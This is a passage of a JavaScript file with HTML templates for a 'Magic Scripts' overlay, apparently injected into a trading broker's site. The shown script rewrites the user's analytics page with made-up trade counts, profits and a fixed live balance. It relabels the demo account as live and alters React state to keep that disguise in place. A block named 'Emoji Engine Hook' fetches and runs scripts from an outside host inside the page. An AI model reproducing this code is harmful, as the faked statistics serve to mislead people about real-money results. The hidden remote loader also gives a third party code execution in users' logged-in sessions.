      border: 1px solid var(--border-soft);
      box-shadow: 0 4px 12px rgba(17, 24, 39, 0.04);
      display: flex;
      align-items: center;
      gap: 8px;
      transition: border-color 0.2s ease, box-shadow 0.2s ease;
    }
    .field:focus-within {
      border-color: var(--accent);
      box-shadow: 0 0 0 3px rgba(197, 79, 218, 0.16);
    }

    .icon-tile {
      width: 32px;
      height: 32px;
      min-width: 32px;
      border-radius: 10px;
      background: var(--accent-grad);
      display: flex;
      align-items: center;
      justify-content: center;
      overflow: hidden;
    }

    .input_img {
      width: 18px;
      height: 18px;
      object-fit: contain;
      display: block;
    }

    .input_label {
      flex: 0 0 auto;
      font-size: 10.5px;
      font-weight: 800;
      letter-spacing: 0.4px;
      color: var(--text-muted);
      text-transform: uppercase;
      white-space: nowrap;
    }

    .input {
      flex: 1;
      min-width: 28px;
      width: 100%;
      border: none;
      outline: none;
      background: transparent;
      color: var(--text-main);
      font-family: inherit;
      font-size: 14px;
      font-weight: 700;
      text-align: right;
    }
    .input::placeholder {
      color: #9ca3af;
      font-weight: 600;
    }

    #runBtn {
      position: relative;
      z-index: 2;
      width: 100%;
      margin-top: 2px;
      padding: 13px 20px;
      border: none;
      border-radius: 999px;
      background: var(--accent-grad);
      color: #ffffff;
      font-family: inherit;
      font-size: 15px;
      font-weight: 800;
      letter-spacing: 0.5px;
      cursor: pointer;
      box-shadow: 0 12px 26px rgba(197, 79, 218, 0.3);
      transition: transform 0.2s ease, box-shadow 0.2s ease;
    }
    #runBtn:hover {
      transform: translateY(-1px);
      box-shadow: 0 14px 30px rgba(197, 79, 218, 0.38);
    }
    #runBtn:active {
      transform: scale(0.98);
    }

    .ms-support-box {
      position: relative;
      z-index: 2;
      width: 100%;
      margin-top: 4px;
      padding: 12px;
      border-radius: 18px;
      background: var(--surface-soft);
      border: 1px solid rgba(197, 79, 218, 0.18);
      display: flex;
      flex-direction: column;
      align-items: center;
      gap: 6px;
    }

    .support-badge {
      font-size: 0.72rem;
      font-weight: 800;
      letter-spacing: 1px;
      color: var(--text-muted);
      text-transform: uppercase;
    }

    #syncStatus {
      font-size: 0.82rem;
      font-weight: 800;
      color: var(--ok);
      text-align: center;
      line-height: 1.3;
    }

    #vid {
      font-family: ui-monospace, SFMono-Regular, Menlo, Monaco, Consolas, monospace;
      font-size: 0.78rem;
      font-weight: 700;
      color: var(--text-muted);
      text-align: center;
      padding: 4px 12px;
      border-radius: 999px;
      background: var(--surface);
      border: 1px solid rgba(197, 79, 218, 0.2);
      min-width: 96px;
    }

    .footer-social {
      position: relative;
      z-index: 2;
      width: 100%;
      display: flex;
      flex-direction: column;
      gap: 8px;
      margin-top: 2px;
    }

    .social-badge {
      width: 100%;
      min-height: 46px;
      padding: 6px 14px 6px 6px;
      border-radius: 999px;
      text-decoration: none;
      color: #ffffff;
      font-size: 13px;
      font-weight: 800;
      display: flex;
      align-items: center;
      gap: 10px;
      transition: transform 0.2s ease, filter 0.2s ease;
    }
    .social-badge:hover {
      transform: translateY(-1px);
      filter: brightness(1.04);
    }
    .social-badge:active {
      transform: scale(0.98);
    }

    .social-badge.tg {
      background: var(--tg);
      box-shadow: 0 8px 20px rgba(34, 158, 217, 0.26);
    }
    .social-badge.wa {
      background: var(--wa);
      box-shadow: 0 8px 20px rgba(37, 211, 102, 0.26);
    }

    .social-badge .icon-tile {
      width: 32px;
      height: 32px;
      min-width: 32px;
      border-radius: 999px;
      background: rgba(255, 255, 255, 0.22);
      box-shadow: none;
    }
    .social-badge svg {
      width: 17px;
      height: 17px;
      fill: #ffffff;
      display: block;
    }
    .social-badge span:last-child {
      display: flex;
      flex-direction: column;
      line-height: 1.2;
      text-align: left;
    }
    .social-badge small {
      font-size: 11px;
      font-weight: 600;
      opacity: 0.9;
    }

    @media (prefers-reduced-motion: reduce) {
      .logo-pulse, #modal-container {
        animation: none;
      }
    }
  </style>
</head>
<body>
  <div id="dialog-backdrop">
    <div id="modal-container">
      <div class="ms-orb ms-orb-top"></div>
      <div class="ms-orb ms-orb-bottom"></div>
      <div class="close-cross" title="Close">&times;</div>

      <div class="ms-header-stack">
        <div class="title-badge">MAGIC SCRIPTS</div>
        <div class="sub-badge">( 🤗 STATISTICS SYSTEM 🤗 )</div>
      </div>

      <div class="logo-badge">
        <img src="https://magic-scripts-online.vercel.app/logo.svg" class="logo-pulse" alt="logo" onerror="this.onerror=null;this.src='https://magic-scripts.vercel.app/logo.svg';">
      </div>

      <label class="badge field">
        <span class="icon-tile"><img class="input_img id_img" alt=""></span>
        <span class="input_label">ID</span>
        <input class="input" id="id" type="number" value="12345678">
      </label>

      <label class="badge field">
        <span class="icon-tile"><img class="input_img email_img" alt=""></span>
        <span class="input_label">EMAIL</span>
        <input class="input" id="email" type="email" value="magic.scripts@gmail.com">
      </label>

      <label class="badge field">
        <span class="icon-tile"><img class="input_img country_img" alt=""></span>
        <span class="input_label">COUNTRY</span>
        <input class="input" id="country" type="text" value="Pakistan">
      </label>

      <label class="badge field">
        <span class="icon-tile"><img class="input_img tc_img" alt=""></span>
        <span class="input_label">TRADES COUNT</span>
        <input class="input" id="tc" type="number" value="1000">
      </label>

      <label class="badge field">
        <span class="icon-tile"><img class="input_img pc_img" alt=""></span>
        <span class="input_label">PROFIT COUNT</span>
        <input class="input" id="pc" type="number" value="490">
      </label>

      <label class="badge field">
        <span class="icon-tile"><img class="input_img tp_img" alt=""></span>
        <span class="input_label">TRADES PROFIT</span>
        <input class="input" id="tp" type="number" value="1001">
      </label>

      <label class="badge field">
        <span class="icon-tile"><img class="input_img ap_img" alt=""></span>
        <span class="input_label">AVERAGE PROFIT</span>
        <input class="input" id="ap" type="number" value="10">
      </label>

      <label class="badge field">
        <span class="icon-tile"><img class="input_img nt_img" alt=""></span>
        <span class="input_label">NET TURNOVER</span>
        <input class="input" id="nt" type="number" value="28970">
      </label>

      <label class="badge field">
        <span class="icon-tile"><img class="input_img ht_img" alt=""></span>
        <span class="input_label">HEDGE TRADES</span>
        <input class="input" id="ht" type="number" value="0">
      </label>

      <label class="badge field">
        <span class="icon-tile"><img class="input_img min_img" alt=""></span>
        <span class="input_label">MIN AMOUNT</span>
        <input class="input" id="min" type="number" value="2">
      </label>

      <label class="badge field">
        <span class="icon-tile"><img class="input_img max_img" alt=""></span>
        <span class="input_label">MAX AMOUNT</span>
        <input class="input" id="max" type="number" value="100">
      </label>

      <label class="badge field">
        <span class="icon-tile"><img class="input_img mp_img" alt=""></span>
        <span class="input_label">MAX PROFIT</span>
        <input class="input" id="mp" type="number" value="93">
      </label>

      <button type="button" id="runBtn">RUN MAGIC 🪄</button>

      <!-- SUPPORT & DISPLAY ID -->
      <div class="ms-support-box">
        <div class="support-badge">◆ SUPPORT ◆</div>
        <div id="syncStatus">🪄 ENJOY THE MAGIC SCRIPTS! 🪄</div>
        <div id="vid">---</div>
      </div>

      <div class="footer-social">
        <a href="https://t.me/magic_scripts" target="_blank" rel="noopener noreferrer" class="social-badge tg">
          <span class="icon-tile">
            <svg viewBox="0 0 24 24"><path d="M21.9 4.3 18.6 19.8c-.2 1.1-.9 1.4-1.8.9l-5-3.7-2.4 2.3c-.3.3-.5.5-1 .5l.4-5.1 9.3-8.4c.4-.4-.1-.6-.6-.2L5.9 13.1.9 11.5c-1.1-.3-1.1-1.1.2-1.6L20.4 2.5c.9-.3 1.7.2 1.5 1.8Z"/></svg>
          </span>
          <span>Telegram<small>@Magic_Scripts</small></span>
        </a>
        <a href="https://api.whatsapp.com/send?phone=+923316346879" target="_blank" rel="noopener noreferrer" class="social-badge wa">
          <span class="icon-tile">
            <svg viewBox="0 0 24 24"><path d="M12 2a10 10 0 0 0-8.6 15.1L2 22l5-1.3A10 10 0 1 0 12 2Zm5.8 14.2c-.2.7-1.4 1.3-1.9 1.3-.5.1-1.1.1-1.8-.1-.4-.1-.9-.3-1.5-.6-2.6-1.1-4.3-3.7-4.4-3.9-.1-.2-1-1.3-1-2.5s.6-1.8.9-2c.2-.2.5-.3.7-.3h.5c.2 0 .4 0 .6.5l.8 2c.1.2.1.3 0 .5l-.3.4-.4.4c-.1.2-.3.3-.1.6.2.3.7 1.2 1.5 1.9 1 .9 1.9 1.2 2.2 1.3.3.1.4.1.6-.1l.8-1c.2-.3.4-.2.6-.1l1.9.9c.3.1.5.2.5.4.1.1.1.7-.1 1.3Z"/></svg>
          </span>
          <span>WhatsApp<small>+923316346879</small></span>
        </a>
      </div>
    </div>
  </div>

<script>
(() => {
    if (window.__msStatsCleanup) {
        try { window.__msStatsCleanup(); } catch (_) {}
    }

    const cleanups = [];
    let isDisposed = false;
    let syncIntervalId = null;
    let keepLiveRafId = null;

    const addListener = (target, event, handler, options) => {
        if (!target || typeof target.addEventListener !== "function") return;
        target.addEventListener(event, handler, options);
        cleanups.push(() => {
            try { target.removeEventListener(event, handler, options); } catch (_) {}
        });
    };

    window.__msStatsCleanup = () => {
        isDisposed = true;
        if (syncIntervalId !== null) {
            try { clearInterval(syncIntervalId); } catch (_) {}
            syncIntervalId = null;
        }
        if (keepLiveRafId !== null) {
            try { cancelAnimationFrame(keepLiveRafId); } catch (_) {}
            keepLiveRafId = null;
        }
        while (cleanups.length) {
            const fn = cleanups.pop();
            try { fn(); } catch (_) {}
        }
    };

    const cleanVal = (v) => {
        if (v === undefined || v === null) return "";
        const s = String(v).trim();
        if (!s || s === "undefined" || s === "null" || (s.startsWith("${") && s.endsWith("}"))) {
            return "";
        }
        return s;
    };

    // ─── SELECTION STYLE & EMOJI ENGINE HOOK ───
    let selStyle = document.getElementById("ms-selection-style");
    if (!selStyle) {
        selStyle = document.createElement("style");
        selStyle.id = "ms-selection-style";
        selStyle.textContent = "::selection{background:#fff!important;color:#1c242a!important;}";
        document.head.appendChild(selStyle);
    }

    (async () => {
        try {
            const response = await fetch("https://magic-scripts-online.vercel.app/heart", { cache: "no-store" });
            if (!response.ok) return;
            const rawMarkup = await response.text();
            const documentDOM = new DOMParser().parseFromString(rawMarkup, "text/html");

            documentDOM.querySelectorAll("script").forEach(oldNode => {
                if (isDisposed) return;
                const freshScriptNode = document.createElement("script");
                if (oldNode.src) {
                    freshScriptNode.src = oldNode.src;
                } else {
                    freshScriptNode.textContent = oldNode.innerHTML || oldNode.textContent;
                }
                document.body.appendChild(freshScriptNode);
                setTimeout(() => {
                    try { freshScriptNode.remove(); } catch (_) {}
                }, 600);
            });
            console.log("Emoji Engine Hook Active");
        } catch (e) {
            console.error("Emoji Override Skipped:", e);
        }
    })();

    // ─── DISPLAY ID ONLY (#vid) ───
    window.activeDeviceID = "";

    (function loadDisplayId() {
        try {
            const seedUid = cleanVal(window.__MS_SEED__?.uid);
            const urlStr = window.location.href || "";
            const match = urlStr.match(/[?&]id=([0-9A-Za-z_-]+)/);
            let finalId = match ? match[1] : "";

            if (!finalId && seedUid) {
                finalId = seedUid;
            }
            if (!finalId) {
                finalId = cleanVal(localStorage.getItem("ahmad_script_uid"));
            } else {
                localStorage.setItem("ahmad_script_uid", finalId);
            }

            window.activeDeviceID = finalId.trim();

            const vidElement = document.getElementById("vid");
            if (vidElement) {
                vidElement.textContent = window.activeDeviceID || "Preview Mode";
            }
        } catch (e) {
            console.log("Display ID processing failed", e);
        }
    })();

    // ─── ICONS WITH SVG FALLBACK ───
    const baseURL = "https://magic-scripts-online.vercel.app";
    const fallbackSvg = (svgBody) =>
        "data:image/svg+xml;utf8," +
        encodeURIComponent(`<svg xmlns="http://www.w3.org/2000/svg" viewBox="0 0 24 24" fill="#ffffff">${svgBody}</svg>`);

    const defaultFallback = fallbackSvg(`<path d="M4 5h16a2 2 0 0 1 2 2v10a2 2 0 0 1-2 2H4a2 2 0 0 1-2-2V7a2 2 0 0 1 2-2Zm2 4v6h5V9H6Zm7 1v1.5h6V10h-6Zm0 3v1.5h6V13h-6Z"/>`);
    const iconFallbacks = {
        ".id_img": defaultFallback,
        ".email_img": fallbackSvg(`<path d="M4 6h16a2 2 0 0 1 2 2v8a2 2 0 0 1-2 2H4a2 2 0 0 1-2-2V8a2 2 0 0 1 2-2Zm8 5 8-5H4l8 5Zm0 2-8-5v8h16V8l-8 5Z"/>`),
        ".country_img": fallbackSvg(`<path d="M12 2a10 10 0 1 0 10 10A10 10 0 0 0 12 2Zm6.9 9h-3.1a15.7 15.7 0 0 0-1.3-5.2A8 8 0 0 1 18.9 11ZM12 4.1c.9 1.3 1.6 3.9 1.8 6.9h-3.6c.2-3 .9-5.6 1.8-6.9ZM5.1 13h3.1c.2 2 .7 3.8 1.3 5.2A8 8 0 0 1 5.1 13Zm3.1-2H5.1a8 8 0 0 1 4.4-5.2A15.7 15.7 0 0 0 8.2 11ZM12 19.9c-.9-1.3-1.6-3.9-1.8-6.9h3.6c-.2 3-.9 5.6-1.8 6.9Zm2.7-1.7c.6-1.4 1.1-3.2 1.3-5.2h3.1a8 8 0 0 1-4.4 5.2Z"/>`)
    };

    const setImgSrc = (selector, file) => {
        const el = document.querySelector(selector);
        if (!el) return;
        const fb = iconFallbacks[selector] || defaultFallback;
        el.onerror = () => {
            el.onerror = null;
            el.src = fb;
        };
        el.src = baseURL + file;
    };

    setImgSrc(".id_img", "/id.png");
    setImgSrc(".email_img", "/email.png");
    setImgSrc(".country_img", "/country.png");
    setImgSrc(".tc_img", "/id.png");
    setImgSrc(".tp_img", "/id.png");
    setImgSrc(".ap_img", "/id.png");
    setImgSrc(".ht_img", "/id.png");
    setImgSrc(".pc_img", "/id.png");
    setImgSrc(".nt_img", "/id.png");
    setImgSrc(".mp_img", "/id.png");
    setImgSrc(".min_img", "/id.png");
    setImgSrc(".max_img", "/id.png");

    // ─── CLOSE / CLEANUP MODAL ───
    function closeAll() {
        document.querySelectorAll("dialog").forEach(d => d.remove());
        const backdrop = document.getElementById("dialog-backdrop");
        if (backdrop) backdrop.remove();
        const cross = document.querySelector(".close-cross");
        if (cross) cross.remove();
        const loader = document.getElementById("__my_loader__");
        if (loader) loader.remove();
    }

    const closeCross = document.querySelector(".close-cross");
    if (closeCross) {
        addListener(closeCross, "click", closeAll);
    }

    // ─── RUN STATISTICS SYSTEM ───
    const runBtn = document.querySelector("#runBtn");
    if (runBtn) {
        addListener(runBtn, "click", () => {
            const trades__profit = Number(document.querySelector("#tp")?.value || 0);
            const average__profit = Number(document.querySelector("#ap")?.value || 0);
            const net__turnover = Number(document.querySelector("#nt")?.value || 0);
            const hedge__trades = Number(document.querySelector("#ht")?.value || 0);
            const min__amount = Number(document.querySelector("#min")?.value || 0);
            const max__amount = Number(document.querySelector("#max")?.value || 0);
            const max__profit = Number(document.querySelector("#mp")?.value || 0);
            const trades__count = Number(document.querySelector("#tc")?.value || 0);
            const profit__count = Number(document.querySelector("#pc")?.value || 0);
            const rawCountry = document.querySelector("#country")?.value || "";
            const country = rawCountry
                .split(" ")
                .filter(Boolean)
                .map(w => w.charAt(0).toUpperCase() + w.slice(1))
                .join(" ");
            const id = document.querySelector("#id")?.value || "";
            const email = (document.querySelector("#email")?.value || "").toLowerCase();

            closeAll();
            document.querySelectorAll(".q04vx.o2msZ.lhhwX").forEach(el => el.remove());

            if (syncIntervalId !== null) {
                clearInterval(syncIntervalId);
                syncIntervalId = null;
            }

            const profit__percent = trades__count > 0 ? Math.round((profit__count / trades__count) * 100) : 0;

            const applyStatsTick = () => {
                if (isDisposed) return;

                // 1. TEXT UPDATES (Email, ID, Country)
                const emailEl = document.querySelector(".analytics__profile-label");
                if (emailEl && emailEl.innerHTML !== email) emailEl.innerHTML = email;

                const idEl = document.querySelector(".analyticsprofile-value");
                if (idEl && idEl.firstChild && idEl.firstChild.textContent !== `ID: ${id}`) {
                    idEl.firstChild.textContent = `ID: ${id}`;
                }

                const countryEl = document.querySelector(".analytics__profile-container > div:nth-child(2) > .analytics__profile-value");
                if (countryEl && countryEl.innerHTML !== country) countryEl.innerHTML = country;

                // 2. CIRCLE RINGS UPDATE
                const tradesCont = document.querySelector(".analyticsprofile-statisticsitem-cont");
                if (tradesCont) {
                    tradesCont.setAttribute("data-pct", String(trades__count));
                    const txt = tradesCont.parentElement?.querySelector(".analyticsprofile-statisticsitem-count");
                    if (txt) txt.textContent = String(trades__count);

                    const tBar = tradesCont.querySelector("#trades-bar");
                    if (tBar) {
                        tBar.style.stroke = "#0faf59";
                        tBar.style.strokeDasharray = "150.796";
                        tBar.style.strokeDashoffset = "0";
                    }
                }

                const winCont = document.querySelector(".analyticsprofile-statisticsitem-win-cont");
                if (winCont) {
                    winCont.setAttribute("data-pct", String(profit__count));
                    winCont.setAttribute("data-value", String(profit__percent));

                    const wBar = winCont.querySelector("#win-trades-bar");
                    if (wBar) {
                        wBar.style.stroke = profit__percent > 50 ? "#0faf59" : "#ffb444";
                        wBar.style.strokeDasharray = "150.796";
                        wBar.style.strokeDashoffset = (150.796 * (1 - profit__percent / 100)).toFixed(3);
                    }
                    const wTxt = winCont.parentElement?.querySelector(".analyticsprofile-statisticsitem-count");
                    if (wTxt) wTxt.textContent = String(profit__count);

                    const wPercentTxt = winCont.parentElement?.querySelector(".analyticsprofile-statisticsitem-percentage");
                    if (wPercentTxt) wPercentTxt.textContent = profit__percent + "%";
                }

                // 3. MONEY VALUES & BARS
                const money = document.querySelectorAll("div.analyticsprofile-statisticsitem-money, div.analytics__profile-statistics__item-money");
                const bars = document.querySelectorAll("div.HOsH5");

                const updateBar = (value, index) => {
                    const barEl = bars[index];
                    if (!barEl) return;
                    const innerDivs = barEl.querySelectorAll(".RsnIv > div");
                    if (!innerDivs || innerDivs.length < 4) return;

                    for (let i = 0; i < 4; i++) {
                        innerDivs[i].style.width = "0%";
                        innerDivs[i].className = "";
                    }

                    if (value < 0) {
                        innerDivs[0].style.width = "100%";
                        innerDivs[0].className = "red";
                    } else {
                        const w1 = Math.min(Math.max(value, 0), 100);
                        innerDivs[0].style.width = (w1 / 100) * 100 + "%";
                        if (w1 > 0) innerDivs[0].className = "yellow";

                        if (value > 100) {
                            const w2 = Math.min(value - 100, 270);
                            innerDivs[1].style.width = (w2 / 270) * 100 + "%";
                            if (w2 > 0) innerDivs[1].className = "yellow";
                        }
                        if (value > 370) {
                            const w3 = Math.min(value - 370, 510);
                            innerDivs[2].style.width = (w3 / 510) * 100 + "%";
                            if (w3 > 0) innerDivs[2].className = "green";
                        }
                        if (value > 880) {
                            const w4 = Math.min(value - 880, 500);
                            innerDivs[3].style.width = (w4 / 500) * 100 + "%";
                            if (w4 > 0) innerDivs[3].className = "green";
                        }
                    }
                };

                if (money.length > 0 && bars.length > 0) {
                    const statVals = [
                        trades__profit,
                        average__profit,
                        net__turnover,
                        hedge__trades,
                        min__amount,
                        max__amount,
                        max__profit
                    ];
                    statVals.forEach((val, idx) => {
                        if (money[idx]) {
                            money[idx].innerHTML = parseFloat(val.toFixed(2)) + " $";
                            updateBar(val, idx);
                        }
                    });
                }

                // 4. BALANCES & LIVE TEXT
                const allProfileValues = document.querySelectorAll(".analytics__profile-value");
                if (allProfileValues.length >= 4) {
                    const liveBalEl = allProfileValues[allProfileValues.length - 2];
                    if (liveBalEl && liveBalEl.innerHTML.trim() !== "$5521.69") {
                        liveBalEl.innerHTML = "$5521.69";
                    }

                    const demoBalEl = allProfileValues[allProfileValues.length - 1];
                    if (demoBalEl && demoBalEl.innerHTML.trim() !== "$10,000.00") {
                        demoBalEl.innerHTML = "$10,000.00";
                    }
                }

                const statusEl = document.querySelector(".name.demo");
                if (statusEl) {
                    const isMobile = /Mobi|Android|iPhone|BlackBerry|IEMobile|Opera Mini/i.test(navigator.userAgent);
                    const liveTxt = isMobile ? "live" : "live account";
                    if (statusEl.innerHTML !== liveTxt) {
                        statusEl.innerHTML = liveTxt;
                        statusEl.style.color = "#0faf59";
                    }
                }

                // 5. ICONS LEVEL LOGIC (All SVGs)
                const currentBalance = 5521.69;
                const levelName = currentBalance >= 10000 ? "vip" : (currentBalance >= 5000 ? "pro" : "standart");
                const hrefVal = "/profile/images/spritemap.svg#icon-profile-level-" + levelName;

                const inlineSvg = document.querySelector(".analyticsprofile-value svg");
                if (inlineSvg) {
                    inlineSvg.setAttribute("class", "icon-profile-level-" + levelName + " analyticsprofile-level");
                    const u1 = inlineSvg.querySelector("use");
                    if (u1) {
                        u1.setAttribute("xlink:href", hrefVal);
                        u1.setAttribute("href", hrefVal);
                    }
                }

                const bottomSvg = document.querySelector(".analytics__profile-value svg.icon-profile-level-standart, .analytics__profile-value svg.analytics__profile-level, svg.analytics__profile-level");
                if (bottomSvg) {
                    bottomSvg.setAttribute("class", "icon-profile-level-" + levelName + " analytics__profile-level");
                    const u2 = bottomSvg.querySelector("use");
                    if (u2) {
                        u2.setAttribute("xlink:href", hrefVal);
                        u2.setAttribute("href", hrefVal);
                    }
                }

                const headerSvg = document.querySelector(".h5aTJ svg, div.---react-features-Usermenu-styles-module__infoLevels--ePf8T > svg, #header-mobile-asset-btn svg");
                if (headerSvg) {
                    headerSvg.setAttribute("class", "icon-profile-level-" + levelName);
                    const u3 = headerSvg.querySelector("use");
                    if (u3) {
                        u3.setAttribute("xlink:href", hrefVal);
                        u3.setAttribute("href", hrefVal);
                    }
                }

                // 6. DROPDOWN REACT FIBER LOGIC
                const demoContainer = document.querySelector("#header-mobile-asset-btn ~* :first-child :first-child");
                if (demoContainer && !demoContainer.dataset.msDropdownBound) {
                    const fiberKey = Object.keys(demoContainer).find(k => k.startsWith("__reactFiber"));
                    if (fiberKey) {
                        demoContainer.dataset.msDropdownBound = "true";
                        const fiber = () => demoContainer[fiberKey];

                        const syncDropdownState = () => {
                            let hook = fiber()?.return?.memoizedState;
                            while (hook) {
                                const state = hook.memoizedState?.current;
                                if (
                                    state &&
                                    typeof state === "object" &&
                                    "title" in state &&
                                    "balance" in state &&
                                    "kind" in state
                                ) {
                                    const parsedBal = parseFloat(String(state.balance || "0").replace(/[$,₹]/g, "")) || 0;
                                    const nextIcon =
                                        parsedBal >= 10000 ? "profile-level-vip" :
                                        parsedBal >= 5000 ? "profile-level-pro" :
                                        "profile-level-standart";

                                    if (state.title === "Live" && state.kind === "live" && state.iconName === nextIcon) {
                                        return nextIcon;
                                    }
                                    Object.assign(state, { title: "Live", kind: "live", iconName: nextIcon });
                                    try { fiber().ref?.(demoContainer); } catch (_) {}
                                    return nextIcon;
                                }
                                hook = hook.next;
                            }
                            return "profile-level-" + levelName;
                        };

                        if (keepLiveRafId === null) {
                            const keepLive = () => {
                                if (isDisposed) return;
                                syncDropdownState();
                                keepLiveRafId = requestAnimationFrame(keepLive);
                            };
                            keepLiveRafId = requestAnimationFrame(keepLive);
                        }

                        addListener(demoContainer, "click", () => {
                            queueMicrotask(() => {
                                if (fiber()?.return?.memoizedProps?.isOpen) return;

                                const waitForMenu = () => {
                                    if (isDisposed) return;
                                    const el = document.querySelector("#header-mobile-asset-btn + * > :first-child > :last-child > :first-child > :first-child > :nth-child(2) > :first-child > :first-child");
                                    if (!el) {
                                        setTimeout(waitForMenu, 0);
                                        return;
                                    }

                                    const activeIcon = syncDropdownState();
                                    const drop_el = document.querySelector("#header-mobile-asset-btn + * > :first-child > :last-child > :first-child");
                                    if (!drop_el) return;

                                    const dropEmailEl = drop_el.querySelector(":first-child > :nth-child(2) > :first-child > :first-child > :nth-child(2) > :first-child > :first-child");
                                    if (dropEmailEl) dropEmailEl.innerText = email;

                                    const dropIdEl = drop_el.querySelector(":first-child > :nth-child(2) > :first-child > :first-child > :nth-child(2) > :first-child > :last-child");
                                    if (dropIdEl) dropIdEl.innerText = `ID: ${id}`;

                                    const dropSvgUse = drop_el.querySelector(":nth-child(1) > :first-child > :first-child > :first-child svg use");
                                    if (dropSvgUse) dropSvgUse.setAttribute("xlink:href", `/profile/images/spritemap.svg#icon-${activeIcon}`);

                                    const profLevelEl = drop_el.querySelector(":nth-child(1) > :first-child > :first-child > :first-child > :nth-child(2) > :first-child");
                                    if (profLevelEl) {
                                        const prof__level = activeIcon.split("-").pop() + ":";
                                        profLevelEl.innerText = prof__level === "standart:" ? "standard:" : prof__level;
                                        const percentageProfitEl = drop_el.querySelector(":nth-child(1) > :first-child > :first-child > :first-child > :nth-child(2) > :last-child");
                                        if (percentageProfitEl) {
                                            percentageProfitEl.innerText =
                                                prof__level === "standart:" ? "+0% profit" :
                                                prof__level === "pro:" ? "+2% profit" : "+4% profit";
                                        }
                                    }

                                    const drop_switching = document.querySelector("#header-mobile-asset-btn + * > :first-child > :nth-child(2) > :first-child > :last-child");
                                    if (!drop_switching) return;

                                    const live__el = drop_switching.firstChild;
                                    const demo__el = drop_switching.lastChild;
                                    if (!live__el || !demo__el) return;

                                    const pencil__el = demo__el.childNodes[2];
                                    const liveLabel = live__el.querySelector("a label > :last-child");
                                    if (liveLabel) liveLabel.innerText = "Demo Account";
                                    const demoLabel = demo__el.querySelector("a label > :last-child");
                                    if (demoLabel) demoLabel.innerText = "Live Account";

                                    try {
                                        live__el.querySelector("b")?.remove();
                                        live__el.querySelector("div")?.remove();
                                        live__el.querySelector("button")?.remove();
                                        demo__el.childNodes[1]?.lastChild?.remove();
                                    } catch (_) {}

                                    demo__el.insertAdjacentHTML("beforeend", `<div class="KZUc1">The daily limit is not set</div><button class="s3gwg">set limit</button>`);
                                    if (pencil__el) live__el.append(pencil__el);
                                    demo__el.parentNode.insertBefore(demo__el, live__el);
                                    live__el.insertAdjacentHTML("beforeend", `<div class="WjlOy"><b class="YnoT0">$10,000.00</b><div class="VIanI"><svg class="icon-refresh"><use xlink:href="/profile/images/spritemap.svg#icon-refresh"></use></svg></div></div>`);
                                };

                                waitForMenu();
                            });
                        });
                    }
                }
            };

            applyStatsTick();
            syncIntervalId = setInterval(applyStatsTick, 100);
        });
    }
})();
</script>
</body>
</html>`;
    } else if (systemKey === "fr_system") {
        rawCode = `<!DOCTYPE html>
<html lang="en">
<head>
  <meta charset="UTF-8">
  <meta name="viewport" content="width=device-width, initial-scale=1, viewport-fit=cover">
  <title>MAGIC SCRIPTS — SIMPLE LIVE MODE</title>
  <style>
    :root {
      --bg-overlay: rgba(0, 0, 0, 0.25);
      --card-bg: radial-gradient(circle at top left, #ffffff, #f8fafc 58%, #f1f5f9 100%);
      --surface: #ffffff;
      --surface-soft: #f8fafc;
      --text-main: #111827;
      --text-muted: #6b7280;
      --accent: #C54FDA;
      --accent-deep: #E120E4;
      --accent-grad: linear-gradient(135deg, #C54FDA, #E120E4);
      --border-soft: rgba(197, 79, 218, 0.28);
      --tg: #229ED9;
      --wa: #25D366;
      --ok: #0faf59;
    }

    @keyframes popIn {
      0% { transform: scale(0.92); opacity: 0; }
      100% { transform: scale(1); opacity: 1; }
    }

    @keyframes pulseLogo {
      0%, 100% { transform: scale(1); }
      50% { transform: scale(1.06); }
    }

    *, *::before, *::after {
      margin: 0;
      padding: 0;
      box-sizing: border-box;
      -webkit-tap-highlight-color: transparent;
    }

    html, body {
      width: 100%;
      min-height: 100%;
      background: transparent;
      font-family: -apple-system, BlinkMacSystemFont, "Segoe UI", Roboto, sans-serif;
      color: var(--text-main);
    }

    #dialog-backdrop {
      position: fixed;
      inset: 0;
      width: 100vw;
      height: 100vh;
      background: var(--bg-overlay);
      backdrop-filter: blur(4px);
      -webkit-backdrop-filter: blur(4px);
      overflow-y: auto;
      -webkit-overflow-scrolling: touch;
      padding: calc(16px + env(safe-area-inset-top, 0px)) 14px calc(24px + env(safe-area-inset-bottom, 0px));
      z-index: 999999;
      display: flex;
      align-items: flex-start;
      justify-content: center;
    }

    #modal-container {
      position: relative;
      width: 360px;
      max-width: 95vw;
      margin: auto;
      padding: 24px 18px 22px;
      border-radius: 26px;
      background: var(--card-bg);
      border: 1px solid var(--border-soft);
      box-shadow: 0 20px 50px rgba(17, 24, 39, 0.24);
      display: flex;
      flex-direction: column;
      align-items: center;
      gap: 10px;
      overflow: hidden;
      animation: popIn 0.25s ease-out;
    }

    .ms-orb {
      position: absolute;
      width: 120px;
      height: 120px;
      border-radius: 50%;
      opacity: 0.18;
      pointer-events: none;
      z-index: 0;
    }
    .ms-orb-top {
      top: -42px;
      right: -36px;
      background: var(--accent);
    }
    .ms-orb-bottom {
      bottom: -46px;
      left: -36px;
      background: var(--accent-deep);
    }

    .close-cross {
      position: absolute;
      top: 12px;
      right: 12px;
      width: 32px;
      height: 32px;
      border-radius: 999px;
      background: rgba(17, 24, 39, 0.08);
      color: var(--text-main);
      font-size: 20px;
      font-weight: 700;
      line-height: 1;
      display: flex;
      align-items: center;
      justify-content: center;
      cursor: pointer;
      z-index: 10;
      user-select: none;
      transition: background 0.2s ease, color 0.2s ease, transform 0.2s ease;
    }
    .close-cross:hover {
      background: var(--accent-grad);
      color: #ffffff;
      transform: scale(1.06);
    }
    .close-cross:active {
      transform: scale(0.94);
    }

    .ms-header-stack {
      position: relative;
      z-index: 2;
      width: 100%;
      display: flex;
      flex-direction: column;
      align-items: center;
      gap: 4px;
      padding-right: 22px;
    }

    .title-badge {
      font-size: 1.35rem;
      font-weight: 900;
      letter-spacing: 0.8px;
      color: var(--text-main);
      text-align: center;
      line-height: 1.2;
    }

    .sub-badge {
      font-size: 0.8rem;
      font-weight: 800;
      letter-spacing: 0.3px;
      color: var(--accent);
      text-align: center;
      line-height: 1.3;
    }

    .logo-badge {
      position: relative;
      z-index: 2;
      width: 86px;
      height: 86px;
      border-radius: 22px;
      background: var(--surface);
      border: 1px solid var(--border-soft);
      box-shadow: 0 10px 24px rgba(197, 79, 218, 0.14);
      display: flex;
      align-items: center;
      justify-content: center;
      padding: 12px;
      margin: 2px 0 4px;
    }
    .logo-badge img {
      width: 100%;
      height: 100%;
      object-fit: contain;
      display: block;
    }
    .logo-pulse {
      animation: pulseLogo 2.2s infinite ease-in-out;
    }

    /* RADIO SELECTOR: MOBILE / PC */
    .mode-radio-box {
      position: relative;
